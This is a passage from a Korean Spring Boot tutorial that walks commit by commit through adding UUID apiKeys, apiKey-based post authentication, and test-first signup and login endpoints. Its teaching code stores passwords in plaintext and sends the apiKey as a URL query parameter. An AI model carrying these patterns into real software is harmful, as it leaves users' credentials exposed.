  1. 매 요청마다 개인정보(아이디·비밀번호)가 네트워크를 타고 전달됩니다.
  2. 앱이 내 아이디·비밀번호를 저장하고 있어야 합니다.
- 해결 방향: 인증정보로 `username`/`password` 대신 **API KEY**를 쓰기로 합니다. 14강에서 회원마다 `apiKey`를 만들고, 15강에서 글 작성 인증을 `apiKey`로 바꿉니다.

## 14강: 회원에게 `apiKey` 부여

13강에서 정한 대로 인증정보를 `username`/`password`에서 **API KEY**로 바꾸기 위한 준비 단계입니다. 회원마다 겹치지 않는 무작위 문자열 `apiKey`를 하나씩 만들어 저장합니다. `apiKey`로 회원을 찾고 글 작성에서 실제로 쓰는 것은 다음 강(15강)입니다.

아이디(`username`)와 `apiKey`는 둘 다 "회원 한 명"을 가리키는 값이므로 DB에서 중복을 막도록 유니크 설정도 함께 합니다.

### 커밋 014: 회원에 `apiKey` 추가, `username`·`apiKey` 유니크 설정 (14강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/entity/Member.java` | `apiKey` 필드 추가, 생성자에서 UUID로 값 생성. `username`·`apiKey`에 `@Column(unique = true)` |

모든 회원이 가입하는 순간 자기만의 `apiKey`를 갖게 됩니다. 아직 이 값을 쓰는 곳은 없어서 API 동작은 그대로입니다(글 작성은 여전히 `username`/`password`).

#### 코드 상세 설명

> 줄 번호는 014 커밋 시점의 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**`Member.java`**

```java
 9  import java.util.UUID;
...
14  public class Member extends BaseEntity {
15      @Column(unique = true)
16      private String username;
17      private String password;
18      private String nickname;
19      @Column(unique = true)
20      private String apiKey;
21
22      public Member(String username, String password, String nickname) {
23          this.username = username;
24          this.password = password;
25          this.nickname = nickname;
26          this.apiKey = UUID.randomUUID().toString();
27      }
```

- **[15]** `@Column(unique = true)`: JPA가 테이블을 만들 때 이 컬럼에 **유니크 제약조건**을 겁니다. 같은 `username`을 가진 행이 두 개 저장되려 하면 DB가 거부합니다. 지금까지는 같은 아이디로 두 번 가입하는 것을 막는 장치가 전혀 없었습니다.
- **[19~20]** 새 필드 `apiKey`. 이 값이 앞으로 회원의 **신분증** 역할을 합니다. 요청에 담긴 `apiKey`로 회원 한 명을 찾아야 하므로 역시 유니크여야 합니다.
- **[26]** `UUID.randomUUID().toString()`: 자바 표준 라이브러리로 `xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx` 형태의 36글자 무작위 문자열을 만듭니다. 사실상 겹칠 일이 없고 추측하기도 어렵습니다. 생성자에서 만들기 때문에 `MemberService.join` → `new Member(...)`로 가입하는 모든 회원(`BaseInitData`의 샘플 회원 포함)이 자동으로 `apiKey`를 갖습니다. 별도 setter는 없습니다.

> 참고: `application.yaml`은 `ddl-auto: update`이고 `BaseInitData.work1`은 회원이 이미 있으면 샘플 회원을 다시 만들지 않습니다. 그래서 이전 강에서 만들어진 `db_dev` 파일을 그대로 쓰면 기존 회원들의 `apiKey`는 비어 있습니다(`null`). 샘플 회원에 `apiKey`가 생기게 하려면 `db_dev` 파일을 지우고 다시 실행하세요. 테스트는 매번 새로 만드는 메모리 DB(`jdbc:h2:mem:db_test`)라서 상관없습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

## 15강: 글 작성 인증을 `apiKey`로

14강에서 모든 회원이 `apiKey`를 갖게 됐으니, 이제 글 작성 API가 `username`/`password` 대신 `apiKey` 하나만 받아서 작성자를 알아내도록 바꿉니다.

이로써 13강에서 정리한 두 문제가 (완벽하지는 않지만) 해결됩니다.

- 매 요청마다 `username`/`password`를 보내야 한다 → 대신 `apiKey`를 보냅니다. `apiKey`가 유출되는 것도 문제지만 아이디·비밀번호가 유출되는 것보다는 낫습니다.
- 클라이언트에 `username`/`password`를 저장해야 한다 → 대신 `apiKey`를 저장합니다.

### 커밋 015: 글 작성 시 `username`/`password` 대신 `apiKey`로 인증 (15강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/repository/MemberRepository.java` | `findByApiKey` 추가 |
| `src/main/java/com/back/domain/member/member/service/MemberService.java` | `findByApiKey` 추가 |
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | `write`가 `username`·`password` 대신 `apiKey`를 받고, 그 값으로 작성자를 찾음 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | 글 작성 테스트(`t1`)가 `user1`의 `apiKey`를 꺼내 `?apiKey=...`로 요청 |

글 작성 요청이 `POST /api/v1/posts?username=user1&password=1234`에서 `POST /api/v1/posts?apiKey=<회원의 apiKey>`로 바뀝니다. 비밀번호 비교 코드가 사라지고 "이 `apiKey`를 가진 회원이 있는가"만 확인합니다.

#### 코드 상세 설명

> 줄 번호는 015 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `MemberRepository.java`**

```java
 8  public interface MemberRepository extends JpaRepository<Member, Integer> {
 9      Optional<Member> findByUsername(String username);
10
11      Optional<Member> findByApiKey(String apiKey);
12  }
```

- **[11]** 메서드 이름만 선언하면 스프링 데이터 JPA가 이름(`findBy` + `ApiKey`)을 해석해 `apiKey` 컬럼으로 조회하는 쿼리를 만들어 줍니다. `findByUsername`과 같은 원리입니다. 14강에서 유니크로 설정했으니 결과는 0개 또는 1개이고, 그래서 `Optional<Member>`로 받습니다.

**② `MemberService.java`**

```java
29      public Optional<Member> findByApiKey(String apiKey) {
30          return memberRepository.findByApiKey(apiKey);
31      }
```

- **[29~31]** 컨트롤러는 리포지터리를 직접 부르지 않고 서비스를 거치므로, 서비스에도 같은 메서드를 둡니다.

**③ `ApiV1PostController.java`**

```java
22  @RestController
23  @Validated
...
79      @PostMapping
80      @Transactional
81      @Operation(summary = "작성")
82      public RsData<PostDto> write(
83              @RequestBody @Valid PostWriteReqBody reqBody,
84              @NotBlank @Size(min = 30, max = 50) String apiKey
85      ) {
86          Member actor = memberService.findByApiKey(apiKey).orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
87
88          Post post = postService.write(actor, reqBody.title, reqBody.content);
```

- **[84]** 매개변수 두 개(`username`, `password`)가 `apiKey` 하나로 바뀌었습니다. `@RequestParam`을 따로 붙이지 않아도 `String` 같은 단순 타입 매개변수는 **같은 이름의 쿼리 파라미터**(`?apiKey=...`)에서 값을 받습니다.
  - `@NotBlank @Size(min = 30, max = 50)`: 클래스에 붙은 `@Validated`(**[23]**) 덕분에 메서드 매개변수도 검증됩니다. UUID는 36글자이므로 30~50글자 범위로 잡았습니다. 값이 없거나 길이가 맞지 않으면 `ConstraintViolationException`이 나고, 기존 `GlobalExceptionHandler`가 `400-1`로 응답합니다.
- **[86]** `apiKey`로 회원을 찾고, 없으면 11강에서 만든 `ServiceException("401-1", ...)`을 던집니다. `GlobalExceptionHandler`가 `resultCode` 앞자리를 보고 **401** 상태로 응답합니다.
  - 이전에는 `401-1`(없는 회원)과 `401-2`(비밀번호 불일치) 두 가지 실패가 있었지만, 이제 비밀번호를 받지 않으므로 비밀번호 비교 줄이 통째로 사라지고 `401-1` 하나만 남습니다.
- **[88]** 찾은 회원(`actor`)을 작성자로 글을 저장하는 부분은 그대로입니다. 인증 방식만 바뀌었습니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 올바른 `apiKey` | `POST /api/v1/posts?apiKey=<user1의 apiKey>` + 제목·내용 | 201, `201-1`, `N번 글이 작성되었습니다.` |
| 없는 `apiKey` (길이는 맞음) | `POST /api/v1/posts?apiKey=<아무 36글자 문자열>` | 401, `401-1`, `존재하지 않는 apiKey 입니다.` |
| `apiKey` 없음 (본문은 올바름) | `POST /api/v1/posts` + 제목·내용 | 400, `400-1` (`apiKey` 검증 실패 메시지) |

**④ `ApiV1PostControllerTest.java`**

```java
34      @Autowired
35      private MemberService memberService;
...
41          Member actor = memberService.findByUsername("user1").get();
42          String actorApiKey = actor.getApiKey();
43
44          ResultActions resultActions = mvc
45                  .perform(
46                          post("/api/v1/posts?apiKey=" + actorApiKey)
```

- **[34~35]** 테스트에서 회원을 조회하려고 `MemberService`를 주입받습니다.
- **[41~42]** `apiKey`는 UUID라서 테스트 코드에 값을 미리 적어 둘 수 없습니다. 그래서 `BaseInitData`가 만든 샘플 회원 `user1`을 DB에서 찾아 그 회원의 `apiKey`를 꺼냅니다.
- **[46]** 꺼낸 `apiKey`를 쿼리 파라미터로 붙여 요청합니다. 나머지 검증(201, `201-1`, 작성자 정보 등)은 이전과 같으므로, "`apiKey`로도 `user1`이 작성자인 글이 만들어진다"를 확인하는 테스트가 됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

## 16강: `apiKey`도 탈취될 수 있다 (커밋 없음)

- `apiKey` 방식으로 바꿨다고 해서 해커가 인증정보를 훔치기가 더 어려워지는 것은 아닙니다. 요청마다 실려 가고 클라이언트에 저장된다는 점은 `username`/`password` 때와 같습니다.
- 달라지는 것은 **피해 규모**입니다. `apiKey`가 새어 나가면 그 서비스에서 내 행세를 당할 수는 있지만, 비밀번호 자체가 드러나는 것보다는 피해가 작습니다(15강 정리: "`apiKey`가 유출되는 것도 문제지만 `username`/`password`가 유출되는 것보다는 낫다"). 완벽한 해결이 아니라 "조금 더 나은" 방식이라는 점을 짚는 강입니다.

## 17강: `apiKey`는 외울 수 없다 (커밋 없음)

- 새로 생긴 문제: `username`/`password`와 달리 `apiKey`(UUID, 예: `3f2b...-...`)는 사람이 외워서 입력할 수 없습니다. 지금은 사용자가 자기 `apiKey`를 알아낼 방법도 없습니다.
- 해결 방향: 외울 수 있는 `username`/`password`로 **로그인**하면 서버가 그 회원의 `apiKey`를 돌려주도록 구조를 바꿉니다. 클라이언트는 받은 `apiKey`를 저장해 두고 이후 요청에 씁니다.
- 로그인을 만들려면 먼저 회원이 직접 가입할 수 있어야 하므로, 18강에서 회원가입부터 구현하고 20강에서 로그인을 구현합니다.

## 18강: 로그인 전에 회원가입부터

17강에서 정한 대로 `username`/`password`로 로그인하면 `apiKey`를 돌려주는 기능을 만들 차례입니다. 그런데 지금까지 회원은 `BaseInitData`가 만든 샘플 회원(`system`, `admin`, `user1`~`user3`)뿐이고, 사용자가 스스로 가입할 API가 없습니다. 그래서 로그인보다 **회원가입 API**(`POST /api/v1/members`)를 먼저 만듭니다.

이 강은 커밋을 둘로 나눕니다. **테스트를 먼저 쓰고, 그 테스트를 통과시키는 구현을 나중에** 하는 순서입니다.

- 016: 회원가입 API가 "어떤 요청을 받아 어떤 응답을 줘야 하는지"를 테스트로 먼저 적습니다. 컨트롤러는 껍데기만 있으므로 이 시점의 테스트는 실패합니다.
- 017: 테스트가 요구한 그대로 요청 본문, 응답 DTO, `join` 메서드를 구현해서 테스트를 통과시킵니다.

이렇게 하면 구현하기 전에 API의 모양(주소, 상태 코드, `resultCode`, 메시지, `data`에 들어갈 항목)을 먼저 확정하게 되고, 구현이 끝났는지는 테스트 통과 여부로 바로 판단할 수 있습니다.

### 커밋 016: 회원가입 테스트와 빈 `ApiV1MemberController` 추가 (18강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | 새 파일. 회원 API 컨트롤러. 주소(`/api/v1/members`)와 `MemberService` 주입만 있고 메서드는 아직 없음 |
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | 새 파일. 회원가입 테스트 `t1` |

**이 커밋의 회원가입 테스트는 실패하는 것이 정상입니다.** 컨트롤러에 회원가입을 처리할 메서드가 없어서 회원이 저장되지 않기 때문입니다. 다음 커밋(017)에서 구현해 통과시킵니다. 컨트롤러 껍데기를 미리 만든 것은 테스트가 `ApiV1MemberController.class`를 참조하므로, 클래스가 있어야 테스트가 **컴파일**되기 때문입니다.

#### 코드 상세 설명

> 줄 번호는 016 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberController.java`**

```java
10  @RestController
11  @RequestMapping("/api/v1/members")
12  @RequiredArgsConstructor
13  @Tag(name = "ApiV1MemberController", description = "API 회원 컨트롤러")
14  public class ApiV1MemberController {
15      private final MemberService memberService;
16  }
```

- **[10]** `@RestController`: 메서드가 돌려주는 객체를 JSON으로 바꿔 응답하는 컨트롤러입니다. `ApiV1PostController`와 같습니다.
- **[11]** 이 컨트롤러의 모든 API 주소 앞에 `/api/v1/members`가 붙습니다. 글(`/api/v1/posts`)과 같은 규칙으로 자원 이름을 복수형으로 씁니다.
- **[12]** `@RequiredArgsConstructor`: Lombok이 `final` 필드를 받는 생성자를 만들어 주고, 스프링이 그 생성자로 `MemberService`를 주입합니다.
- **[13]** `@Tag`: Swagger UI에서 이 컨트롤러의 API를 한 묶음으로 보여 줄 이름과 설명입니다.
- **[15]** 회원가입에 쓸 `MemberService`를 미리 주입받아 둡니다. 메서드는 아직 없습니다.

**② `ApiV1MemberControllerTest.java`**

```java
21  @ActiveProfiles("test")
22  @SpringBootTest
23  @AutoConfigureMockMvc
24  @Transactional
25  public class ApiV1MemberControllerTest {
26      @Autowired
27      private MemberService memberService;
28      @Autowired
29      private MockMvc mvc;
30
31      @Test
32      @DisplayName("회원가입")
33      void t1() throws Exception {
34          ResultActions resultActions = mvc
35                  .perform(
36                          post("/api/v1/members")
37                                  .contentType(MediaType.APPLICATION_JSON)
38                                  .content("""
39                                          {
40                                              "username": "usernew",
41                                              "password": "1234",
42                                              "nickname": "무명"
43                                          }
44                                          """.stripIndent())
45                  )
46                  .andDo(print());
47
48          Member member = memberService.findByUsername("usernew").get();
49
50          resultActions
51                  .andExpect(handler().handlerType(ApiV1MemberController.class))
52                  .andExpect(handler().methodName("join"))
53                  .andExpect(status().isCreated())
54                  .andExpect(jsonPath("$.resultCode").value("201-1"))
55                  .andExpect(jsonPath("$.msg").value("%s님 환영합니다. 회원가입이 완료되었습니다.".formatted(member.getName())))
56                  .andExpect(jsonPath("$.data").exists())
57                  .andExpect(jsonPath("$.data.id").value(member.getId()))
58                  .andExpect(jsonPath("$.data.createDate").value(Matchers.startsWith(member.getCreateDate().toString().substring(0, 20))))
59                  .andExpect(jsonPath("$.data.modifyDate").value(Matchers.startsWith(member.getModifyDate().toString().substring(0, 20))))
60                  .andExpect(jsonPath("$.data.name").value(member.getName()));
61      }
```

- **[21~24]** 글 테스트(`ApiV1PostControllerTest`)와 같은 설정입니다. `test` 프로필(메모리 H2 DB)로 스프링 앱 전체를 띄우고(`@SpringBootTest`), 실제 서버 없이 요청을 흉내 내는 `MockMvc`를 준비하며(`@AutoConfigureMockMvc`), 테스트가 끝나면 DB 변경을 되돌립니다(`@Transactional`). 되돌리기 때문에 `usernew`가 다른 테스트에 남지 않습니다.
- **[36~44]** `POST /api/v1/members`에 `username`·`password`·`nickname`을 JSON 본문으로 보냅니다. 회원가입 API는 이 세 값을 받아야 한다는 뜻입니다.
  - `"""..."""`는 여러 줄 문자열(텍스트 블록)이고, `stripIndent()`는 각 줄 앞의 공통 들여쓰기를 지웁니다.
- **[46]** `print()`: 요청과 응답 내용을 콘솔에 출력해서 실패했을 때 원인을 보기 쉽게 합니다.
- **[48]** 요청이 끝난 뒤 DB에서 `usernew`를 찾습니다. 가입에 성공했다면 있어야 하고, 이 회원의 값이 아래 응답 검증의 기준이 됩니다. 현재 커밋에서는 처리할 메서드가 없어 회원이 저장되지 않으므로 여기의 `.get()`이 빈 `Optional`에서 값을 꺼내려다 `NoSuchElementException`으로 실패합니다.
- **[51~52]** 요청을 처리한 것이 `ApiV1MemberController`의 `join` 메서드여야 합니다. 메서드 이름까지 테스트가 정해 둡니다.
- **[53~54]** 새 자원(회원)을 만들었으므로 HTTP 상태는 **201 Created**, `resultCode`는 `201-1`입니다. 글 작성과 같은 규칙입니다.
- **[55]** 메시지는 `"<닉네임>님 환영합니다. 회원가입이 완료되었습니다."`입니다. `member.getName()`은 `nickname`을 돌려줍니다.
- **[56~60]** `data`에는 가입한 회원 정보가 `id`, `createDate`, `modifyDate`, `name` 네 항목으로 들어가야 합니다. `username`, `password`, `apiKey`는 검증 대상이 아닙니다. 응답에 무엇을 담을지는 다음 커밋의 `MemberDto`가 정합니다.
- **[58~59]** 날짜는 문자열 앞 20글자만 비교합니다(`Matchers.startsWith`). DB에 저장됐다 읽힌 값과 JSON으로 바뀐 값은 초 이하 자릿수가 다를 수 있어서, 글 테스트와 같은 방식으로 앞부분만 맞춥니다.

**테스트 결과**: `./gradlew test` 15개 중 1개 실패

- 실패: `ApiV1MemberControllerTest > 회원가입`

### 커밋 017: 회원가입 API 구현, 응답용 `MemberDto` 추가 (18강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/dto/MemberDto.java` | 새 파일. 응답에 내보낼 회원 정보(`id`, `createDate`, `modifyDate`, `name`)만 담는 DTO |
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | 요청 본문 `MemberJoinReqBody`와 회원가입 메서드 `join` 추가 |

016에서 적어 둔 회원가입 테스트가 요구하는 것(메서드 이름 `join`, 201, `201-1`, 환영 메시지, `data`의 네 항목)을 그대로 구현합니다. 테스트 쪽 코드는 바뀌지 않습니다. 이제 `POST /api/v1/members`로 누구나 가입할 수 있습니다.

#### 코드 상세 설명

> 줄 번호는 017 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `MemberDto.java`**

```java
 7  public record MemberDto(
 8          int id,
 9          LocalDateTime createDate,
10          LocalDateTime modifyDate,
11          String name
12  ) {
13      public MemberDto(Member member) {
14          this(
15                  member.getId(),
16                  member.getCreateDate(),
17                  member.getModifyDate(),
18                  member.getName()
19          );
20      }
21  }
```

- **[7~12]** `PostDto`와 같은 방식의 `record`입니다. 응답 JSON에는 이 네 필드만 나갑니다.
  - `Member` 엔티티를 그대로 응답하면 `username`, `password`, `apiKey`까지 JSON에 실립니다. 특히 `apiKey`는 15강부터 신분증 역할을 하므로 다른 사람에게 보이면 그 회원 행세를 할 수 있습니다. 그래서 **밖으로 내보낼 항목만 고른 DTO**를 따로 둡니다.
- **[11]** 필드 이름은 `nickname`이 아니라 `name`입니다. `Member.getName()`이 닉네임을 돌려주는 것에 맞췄습니다.
- **[13~20]** `Member`를 받아 필요한 값만 꺼내 위의 기본 생성자(`this(...)`)로 넘기는 생성자입니다. 컨트롤러에서 `new MemberDto(member)` 한 줄로 변환할 수 있습니다.

**② `ApiV1MemberController.java`**

```java
28      public record MemberJoinReqBody(
29              @NotBlank
30              @Size(min = 2, max = 30)
31              String username,
32              @NotBlank
33              @Size(min = 2, max = 30)
34              String password,
35              @NotBlank
36              @Size(min = 2, max = 30)
37              String nickname
38      ) {
39      }
40
41      @PostMapping
42      @Transactional
43      public RsData<MemberDto> join(
44              @RequestBody @Valid MemberJoinReqBody reqBody
45      ) {
46          memberService.findByUsername(reqBody.username)
47                  .ifPresent(_ -> {
48                      throw new ServiceException("409-1", "이미 존재하는 아이디입니다.");
49                  });
50
51          Member member = memberService.join(
52                  reqBody.username(),
53                  reqBody.password(),
54                  reqBody.nickname()
55          );
56
57          return new RsData<>(
58                  "201-1",
59                  "%s님 환영합니다. 회원가입이 완료되었습니다.".formatted(member.getName()),
60                  new MemberDto(member)
61          );
62      }
```

- **[28~39]** 요청 본문(JSON)을 받을 `record`입니다. 글 작성의 `PostWriteReqBody`처럼 컨트롤러 안에 둡니다. 세 값 모두 비어 있으면 안 되고(`@NotBlank`) 2~30글자여야 합니다(`@Size`).
- **[41]** `@PostMapping`: 주소를 적지 않았으므로 클래스 주소 그대로 `POST /api/v1/members`입니다.
- **[42]** `@Transactional`: 아이디 중복 확인(조회)과 저장을 하나의 트랜잭션으로 묶습니다.
- **[44]** `@RequestBody`는 JSON 본문을 `MemberJoinReqBody`로 바꾸고, `@Valid`는 [28~39]의 검증을 실행합니다. 검증에 걸리면 `MethodArgumentNotValidException`이 나고 `GlobalExceptionHandler`가 `400-1`로 응답합니다.
- **[46~49]** **아이디 중복 확인.** 같은 `username`의 회원이 이미 있으면(`ifPresent`) `ServiceException("409-1", ...)`을 던집니다. `GlobalExceptionHandler`가 `resultCode` 앞자리를 보고 **409 Conflict**(이미 있는 자원과 충돌)로 응답합니다.
  - 14강에서 `username`을 유니크로 설정했으므로 확인하지 않아도 DB가 중복 저장을 막기는 합니다. 하지만 그때는 DB 예외가 그대로 터져 사용자가 알아보기 어려운 응답이 나갑니다. 저장 전에 먼저 확인해서 의미가 분명한 코드와 메시지로 돌려주는 것입니다.
  - `_`: 람다의 매개변수(찾은 회원)를 쓰지 않을 때 이름 대신 쓰는 **이름 없는 변수**입니다(Java 22부터).
  - `reqBody.username`은 `record`의 필드에 직접 접근한 것입니다. `MemberJoinReqBody`가 이 컨트롤러 클래스 안에 있으므로 `private` 필드에도 접근할 수 있고, 아래 `reqBody.username()`(접근자 메서드)과 같은 값입니다.
- **[51~55]** 기존 `MemberService.join`으로 회원을 저장합니다. `Member` 생성자가 `apiKey`도 함께 만들어 줍니다(14강).
- **[57~61]** `201-1`, 환영 메시지, `MemberDto`를 담은 `RsData`를 돌려줍니다. `ResponseAspect`가 `resultCode` 앞자리를 보고 HTTP 상태를 201로 맞춥니다. 016 테스트가 기대한 응답 그대로입니다.

| 경우 | 요청 본문 (`POST /api/v1/members`) | 응답 |
|---|---|---|
| 새 아이디 | `{"username": "usernew", "password": "1234", "nickname": "무명"}` | 201, `201-1`, `무명님 환영합니다. 회원가입이 완료되었습니다.`, `data`에 `id`·`createDate`·`modifyDate`·`name` |
| 이미 있는 아이디 | `{"username": "user1", "password": "1234", "nickname": "중복"}` | 409, `409-1`, `이미 존재하는 아이디입니다.` |
| 값이 너무 짧음 | `{"username": "a", "password": "1234", "nickname": "무명"}` | 400, `400-1` |

**테스트 결과**: `./gradlew test` 전체 통과 (15개)

## 19강: 아이디 중복 체크를 서비스로

18강에서 아이디 중복 체크를 컨트롤러의 `join` 안에 넣었습니다. 이 강에서는 그 코드를 `MemberService.join`으로 옮기는 **리팩토링**을 합니다. 응답은 그대로이고 코드의 위치만 바뀝니다.

"같은 아이디로 두 번 가입할 수 없다"는 API만의 규칙이 아니라 **회원가입 자체의 규칙**입니다. `MemberService.join`은 컨트롤러뿐 아니라 `BaseInitData`(샘플 회원 생성)에서도 부릅니다. 규칙을 서비스에 두면 누가 `join`을 부르든 항상 지켜지고, 컨트롤러는 요청을 받아 서비스에 넘기고 응답을 만드는 일만 맡게 됩니다.

### 커밋 018: `username` 중복 체크를 컨트롤러에서 `MemberService.join`으로 이동 (19강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/service/MemberService.java` | `join` 맨 앞에 아이디 중복 체크 추가, `ServiceException` import |
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | `join`에서 중복 체크 5줄 삭제 |

동작은 그대로인 리팩토링입니다. 이미 있는 아이디로 가입하면 여전히 409, `409-1`, `이미 존재하는 아이디입니다.`가 나옵니다. 테스트 코드는 바뀌지 않으며, 016에서 추가한 회원가입 테스트가 리팩토링 뒤에도 그대로 통과하는지로 동작이 유지됐음을 확인합니다.

#### 코드 상세 설명

> 줄 번호는 018 커밋(원본 태그 019) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `MemberService.java`**

```java
 5  import com.back.global.exception.ServiceException;
...
20      public Member join(String username, String password, String nickname) {
21          findByUsername(username)
22                  .ifPresent(_ -> {
23                      throw new ServiceException("409-1", "이미 존재하는 아이디입니다.");
24                  });
25
26          Member member = new Member(username, password, nickname);
27
28          return memberRepository.save(member);
29      }
```

- **[21~24]** 017에서 컨트롤러에 있던 코드와 같습니다. 다만 컨트롤러에서는 `memberService.findByUsername(reqBody.username)`이었고, 여기서는 같은 클래스의 `findByUsername`을 바로 부르면서 `join`이 받은 매개변수 `username`을 넘깁니다.
  - 서비스에서 던진 `ServiceException`도 컨트롤러를 거쳐 `GlobalExceptionHandler`까지 올라가므로 응답(409, `409-1`)은 이전과 같습니다.
- **[26~28]** 중복이 없을 때만 여기까지 와서 회원을 만들고 저장합니다.

**② `ApiV1MemberController.java`**

```java
43      public RsData<MemberDto> join(
44              @RequestBody @Valid MemberJoinReqBody reqBody
45      ) {
46          Member member = memberService.join(
47                  reqBody.username(),
48                  reqBody.password(),
49                  reqBody.nickname()
50          );
```

- **[46]** 중복 체크가 빠지고 바로 `memberService.join`을 부릅니다. 컨트롤러에는 "본문을 받아 서비스에 넘기고, 결과를 `RsData`로 감싼다"만 남았습니다.
- 이 커밋에서 컨트롤러는 더 이상 `ServiceException`을 쓰지 않지만 import 줄(**[7]**)은 남아 있습니다. 20강의 로그인 구현에서 다시 씁니다.

**테스트 결과**: `./gradlew test` 전체 통과 (15개)

## 20강: 로그인

17강에서 남겨 둔 문제(`apiKey`는 외울 수 없다)를 해결합니다. 외울 수 있는 `username`과 `password`를 `POST /api/v1/members/login`으로 보내면, 서버가 확인한 뒤 그 회원의 `apiKey`를 돌려줍니다. 클라이언트는 받은 `apiKey`를 저장해 두고 이후 글 작성 등의 요청에 씁니다. 아이디·비밀번호는 로그인할 때 한 번만 네트워크를 타고, 클라이언트에 저장할 필요도 없습니다.

18강과 같은 흐름으로 커밋을 둘로 나눕니다.

- 019: 로그인 API의 요청과 기대 응답을 테스트로 먼저 적습니다. 아직 `login` 메서드가 없으므로 이 테스트는 실패합니다.
- 020: 요청·응답 본문 `record`와 `login` 메서드를 구현해 테스트를 통과시킵니다.

### 커밋 019: 로그인 테스트 추가 (20강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | 로그인 테스트 `t2` 추가 |

**이 커밋의 로그인 테스트(`t2`)는 실패하는 것이 정상입니다.** 컨트롤러에 `/api/v1/members/login`을 처리하는 `login` 메서드가 아직 없기 때문입니다. 18강의 016처럼 "로그인 API는 이렇게 동작해야 한다"를 먼저 정해 두고, 다음 커밋(020)에서 구현합니다. 이번에는 `ApiV1MemberController` 클래스가 이미 있으므로 테스트만 추가해도 컴파일은 됩니다.

#### 코드 상세 설명

> 줄 번호는 019 커밋(원본 태그 020) 시점의 테스트 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

```java
63      @Test
64      @DisplayName("로그인")
65      void t2() throws Exception {
66          ResultActions resultActions = mvc
67                  .perform(
68                          post("/api/v1/members/login")
69                                  .contentType(MediaType.APPLICATION_JSON)
70                                  .content("""
71                                          {
72                                              "username": "user1",
73                                              "password": "1234"
74                                          }
75                                          """.stripIndent())
76                  )
77                  .andDo(print());
78
79          Member member = memberService.findByUsername("user1").get();
80
81          resultActions
82                  .andExpect(handler().handlerType(ApiV1MemberController.class))
83                  .andExpect(handler().methodName("login"))
84                  .andExpect(status().isOk())
85                  .andExpect(jsonPath("$.resultCode").value("200-1"))
86                  .andExpect(jsonPath("$.msg").value("%s님 환영합니다.".formatted(member.getName())))
87                  .andExpect(jsonPath("$.data").exists())
88                  .andExpect(jsonPath("$.data.item").exists())
89                  .andExpect(jsonPath("$.data.item.id").value(member.getId()))
90                  .andExpect(jsonPath("$.data.item.createDate").value(Matchers.startsWith(member.getCreateDate().toString().substring(0, 20))))
91                  .andExpect(jsonPath("$.data.item.modifyDate").value(Matchers.startsWith(member.getModifyDate().toString().substring(0, 20))))
92                  .andExpect(jsonPath("$.data.item.name").value(member.getName()))
93                  .andExpect(jsonPath("$.data.apiKey").value(member.getApiKey()));
94      }
```

- **[68~75]** `POST /api/v1/members/login`에 아이디와 비밀번호를 JSON 본문으로 보냅니다. 로그인도 회원 API이므로 같은 컨트롤러 주소 아래에 `/login`을 붙입니다. `user1`/`1234`는 `BaseInitData`가 만든 샘플 회원입니다.
  - 아이디·비밀번호를 쿼리 파라미터(`?username=...&password=...`)가 아니라 **요청 본문**에 담는다는 점도 테스트가 정해 둡니다.
- **[79]** 비교 기준이 될 `user1`을 DB에서 꺼냅니다. 샘플 회원이라 이미 있으므로 여기서는 실패하지 않습니다. 대신 `login` 메서드가 없어서 처리 메서드 검증(**[82~83]**)부터 실패합니다.
- **[83~85]** `login` 메서드가 처리해야 하고, 새로 만드는 자원이 없으므로 상태는 **200 OK**, `resultCode`는 `200-1`입니다.
- **[86]** 메시지는 `"<닉네임>님 환영합니다."`입니다.
- **[87~92]** `data` 안에 `item`이 있고, 그 안에 회원 정보(`id`, `createDate`, `modifyDate`, `name`)가 들어갑니다. 18강의 회원가입 응답에서 `data`에 바로 있던 네 항목이 여기서는 `data.item` 아래로 한 단계 들어간 모양입니다.
- **[93]** **로그인의 핵심.** `data.apiKey`에 그 회원의 `apiKey`가 그대로 들어 있어야 합니다. 클라이언트는 이 값을 받아 두고 이후 요청에 씁니다. 회원 정보(`item`)와 `apiKey`를 나란히 두었기 때문에, 회원가입 응답처럼 `MemberDto` 자체에는 `apiKey`를 넣지 않아도 됩니다.

**테스트 결과**: `./gradlew test` 16개 중 1개 실패

- 실패: `ApiV1MemberControllerTest > 로그인`

### 커밋 020: 로그인 API 구현, 응답으로 회원 정보와 `apiKey` 반환 (20강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | 요청 본문 `MemberLoginReqBody`, 응답 본문 `MemberLoginResBody`, 로그인 메서드 `login` 추가 |

